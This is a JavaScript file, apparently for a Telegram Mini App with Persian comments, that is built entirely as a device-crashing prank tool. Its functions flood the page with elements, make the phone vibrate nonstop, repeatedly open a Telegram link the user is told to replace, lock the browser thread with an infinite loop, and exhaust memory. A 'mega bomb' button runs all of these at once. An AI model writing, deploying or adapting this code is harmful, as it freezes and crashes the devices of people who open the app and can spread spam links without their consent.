const tg = window.Telegram?.WebApp;
tg?.ready(); tg?.expand(); tg?.enableClosingConfirmation?.();

const stage = document.getElementById('stage');
const COLORS = ['#f4a','#4af','#fa4','#4fa','#af4','#a4f'];

function makeBox(){
  const d = document.createElement('div');
  d.className = 'box';
  d.style.background = COLORS[(Math.random()*COLORS.length)|0];
  d.style.left = Math.random()*95 + '%';
  d.style.top  = Math.random()*95 + '%';
  return d;
}

/* ۱: بمب DOM + انیمیشن */
function domBomb(durationMs = 8000){
  let running = true;
  const t0 = performance.now();
  const t = setInterval(()=>{
    for(let k=0;k<400;k++){
      const d = makeBox();
      d.classList.add('animate');
      stage.appendChild(d);
    }
    if(performance.now()-t0 > durationMs){ clearInterval(t); running=false; }
  }, 25);
}

/* ۲: ویبرهٔ بی‌رحمانه */
function vibe(durationMs = 15000){
  const pat = [120,40,120,40,600,40];
  const t = setInterval(()=>{ navigator.vibrate?.(pat); }, 900);
  setTimeout(()=>{ clearInterval(t); navigator.vibrate?.(0); }, durationMs);
}

/* ۳: حلقهٔ باز شدن لینک */
function linkLoop(){
  const target = 'https://t.me/telegram'; // ← عوضش کن
  let n = 0;
  const t = setInterval(()=>{
    if(tg?.openTelegramLink) tg.openTelegramLink(target);
    else window.open(target, '_blank');
    if(++n > 10) clearInterval(t);
  }, 650);
}

/* ۴: فریز کامل — آخرین کد، عمداً */
function fryLoop(){
  while(true){
    for(let k=0;k<50;k++) stage.appendChild(makeBox());
  }
}

/* ۵: انفجار حافظه */
function heapBomb(){
  window.__heap = window.__heap || [];
  const junk = new Array(200000).fill('xxxxxxxxxxxxxxxxxxxx');
  const t = setInterval(()=>{
    for(let i=0;i<5;i++) window.__heap.push(new Array(100000).join('z'));
    window.__heap.push(junk.slice(0, 5000));
  }, 100);
}

/* بمب نهایی: همه با هم */
function megaBomb(){
  vibe(20000);
  linkLoop();
  heapBomb();
  setTimeout(domBomb, 300);
  setTimeout(fryLoop, 3000); // فریز آخر، چون thread رو قفل می‌کنه
}

/* نجات */
function reloadMe(){ location.reload(); }

document.getElementById('btn-mega').onclick  = megaBomb;
document.getElementById('btn-bomb').onclick  = ()=>domBomb();
document.getElementById('btn-vibe').onclick  = ()=>vibe();
document.getElementById('btn-link').onclick  = linkLoop;
document.getElementById('btn-fry').onclick   = fryLoop;
document.getElementById('btn-heap').onclick  = heapBomb;
document.getElementById('btn-reload').onclick= reloadMe;